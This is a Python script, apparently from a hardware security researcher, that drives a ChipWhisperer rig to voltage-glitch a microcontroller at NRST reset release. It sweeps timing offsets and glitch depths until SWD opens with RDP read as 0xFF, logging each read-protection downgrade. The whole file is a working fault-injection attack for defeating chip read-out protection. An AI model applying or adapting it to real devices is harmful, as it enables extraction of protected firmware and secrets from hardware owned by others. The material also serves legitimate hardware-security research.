#!/usr/bin/env python
"""glitch_swd_nrst.py - MUX-rig downgrade scan using NRST reset (not power-cycle).

Why: scope_vdd_poweroff.py proved that with the mux holding VCAP, target_pwr=False
leaves VDD back-fed at ~0.93V -> no clean POR -> option bytes never re-read ->
downgrade impossible. Grand's downgrade slide uses an NRST TRIGGER. So here we
keep VDD + VCAP powered the whole time and reset with the NRST pin (tio4):
  per shot: tio4 gpio_low (assert reset) -> arm -> tio4 gpio_high (release = t=0,
  rising edge triggers the glitch). VCAP stays mux-fed (effective glitch), VDD
  stays up (no back-feed). The release edge restarts the BootROM option-byte read,
  which is what we glitch.

Oracle = SWD opens + RDP==0xFF. Reports every downgrade across ext x depth.

Env: NS_EXT_MIN(500) NS_EXT_MAX(25000) NS_STEP(250) NS_DEPTHS(10,13,16,19,22,26)
     NS_HOLD_MS(5) NS_SETTLE_MS(50) NS_MAXSHOTS(8000) NS_STOP(0)
Run: /home/tdaly/.cwvenv/bin/python glitch_swd_nrst.py
"""
import os, time, csv
from datetime import datetime
import chipwhisperer as cw
import fpb_jg_dump as F
from fpb_jg_dump import swd_try, rdp_of, NRST

EXT_MIN = int(os.environ.get('NS_EXT_MIN', 500))
EXT_MAX = int(os.environ.get('NS_EXT_MAX', 25000))
STEP    = int(os.environ.get('NS_STEP', 250))
DEPTHS  = [int(x) for x in os.environ.get('NS_DEPTHS', '10,13,16,19,22,26').split(',')]
HOLD    = float(os.environ.get('NS_HOLD_MS', 5)) / 1000.0
SETTLE  = float(os.environ.get('NS_SETTLE_MS', 50)) / 1000.0
MAXSHOTS = int(os.environ.get('NS_MAXSHOTS', 8000))
STOP    = os.environ.get('NS_STOP', '0') == '1'
PASSES  = int(os.environ.get('NS_PASSES', 1))   # re-cover the ext x depth space N times


def configure(scope):
    scope.clock.clkgen_freq = 100e6
    for _ in range(30):
        if scope.clock.adc_locked:
            break
        time.sleep(0.2)
    try:
        scope.clock.adc_src = 'clkgen_x1'; scope.clock.reset_adc()
        time.sleep(0.3); scope.adc.timeout = 0.5
    except Exception:
        pass
    scope.adc.samples = 24400; scope.adc.offset = 0
    scope.adc.basic_mode = 'rising_edge'; scope.adc.decimate = 10
    g = scope.glitch
    g.clk_src = 'clkgen'; g.output = 'enable_only'; g.trigger_src = 'ext_single'
    g.width = 40; g.offset = -45; g.repeat = DEPTHS[0]
    scope.io.glitch_lp = True; scope.io.glitch_hp = False
    scope.trigger.triggers = NRST                 # trigger on NRST-release edge
    scope.io.tio1 = True; scope.io.tio2 = 'high_z'; scope.io.tio3 = 'high_z'
    setattr(scope.io, NRST, 'gpio_high')          # idle: reset released
    scope.io.target_pwr = True; time.sleep(0.5)   # VDD + mux-VCAP stay up throughout


def main():
    print('=' * 68, flush=True)
    print('glitch_swd_nrst - NRST-reset downgrade scan (VDD/VCAP held)', flush=True)
    print(f'ext {EXT_MIN}-{EXT_MAX} step {STEP}  depths={DEPTHS}  '
          f'hold={HOLD*1000:.0f}ms settle={SETTLE*1000:.0f}ms  max={MAXSHOTS}', flush=True)
    print('=' * 68, flush=True)
    scope = cw.scope(); configure(scope)
    g = scope.glitch

    os.makedirs('campaigns', exist_ok=True)
    logp = os.path.join('campaigns', f'swdnrst_{datetime.now():%Y%m%d_%H%M%S}.csv')
    lf = open(logp, 'w', newline=''); lw = csv.writer(lf)
    lw.writerow(['shot', 'ext', 'us', 'depth', 'fired', 'rdp', 'result']); lf.flush()

    shot = 0; ntrig = 0; nland = 0; lands = []
    exts = list(range(EXT_MIN, EXT_MAX + 1, STEP))
    try:
      for _pass in range(PASSES):
        if shot >= MAXSHOTS:
            break
        for depth in DEPTHS:
            g.repeat = depth
            for ext in exts:
                if shot >= MAXSHOTS:
                    break
                shot += 1
                setattr(scope.io, NRST, 'gpio_low')     # assert reset
                time.sleep(HOLD)
                g.ext_offset = ext; scope.arm()
                setattr(scope.io, NRST, 'gpio_high')    # release -> t=0 edge -> trigger
                fired = False
                try:
                    fired = not scope.capture()
                except Exception:
                    pass
                if fired:
                    ntrig += 1
                time.sleep(SETTLE)
                rdp = None
                if swd_try() is not None:
                    try:
                        rdp = rdp_of()
                    except Exception:
                        rdp = None
                res = 'nolink'
                if rdp is not None:
                    res = f'RDP=0x{rdp:02x}'
                    if rdp == 0xff:
                        res = 'DOWNGRADE'; nland += 1; lands.append((ext, depth))
                lw.writerow([shot, ext, round(ext / 100, 2), depth, int(fired),
                             '' if rdp is None else f'0x{rdp:02x}', res]); lf.flush()
                if res == 'DOWNGRADE':
                    print(f'[+] DOWNGRADE ext={ext} ({ext/100:.2f}us) depth={depth} '
                          f'shot#{shot}', flush=True)
                    if STOP:
                        break
                elif rdp is not None and shot % 50 == 0:
                    print(f'    ...{shot} shots trig={ntrig} lands={nland} '
                          f'(SWD opened, RDP=0x{rdp:02x}) depth={depth} ext~{ext}', flush=True)
                elif shot % 100 == 0:
                    print(f'    ...{shot} shots trig={ntrig} lands={nland} '
                          f'(depth={depth} ext~{ext})', flush=True)
            if lands and STOP:
                break
    finally:
        print(f'[=] done: {shot} shots, {ntrig} fired, {nland} downgrades.', flush=True)
        if lands:
            lo = min(e for e, d in lands); hi = max(e for e, d in lands)
            ds = sorted(set(d for e, d in lands))
            print(f'[=] downgrade window: ext {lo}-{hi} ({lo/100:.1f}-{hi/100:.1f}us), '
                  f'depths={ds}, {nland} hits -> {logp}', flush=True)
        else:
            print(f'[=] NO downgrades -> {logp}', flush=True)
        try:
            scope.io.glitch_lp = False; scope.io.glitch_hp = False
            setattr(scope.io, NRST, 'gpio_high')
        except Exception:
            pass
        lf.close()


if __name__ == '__main__':
    main()
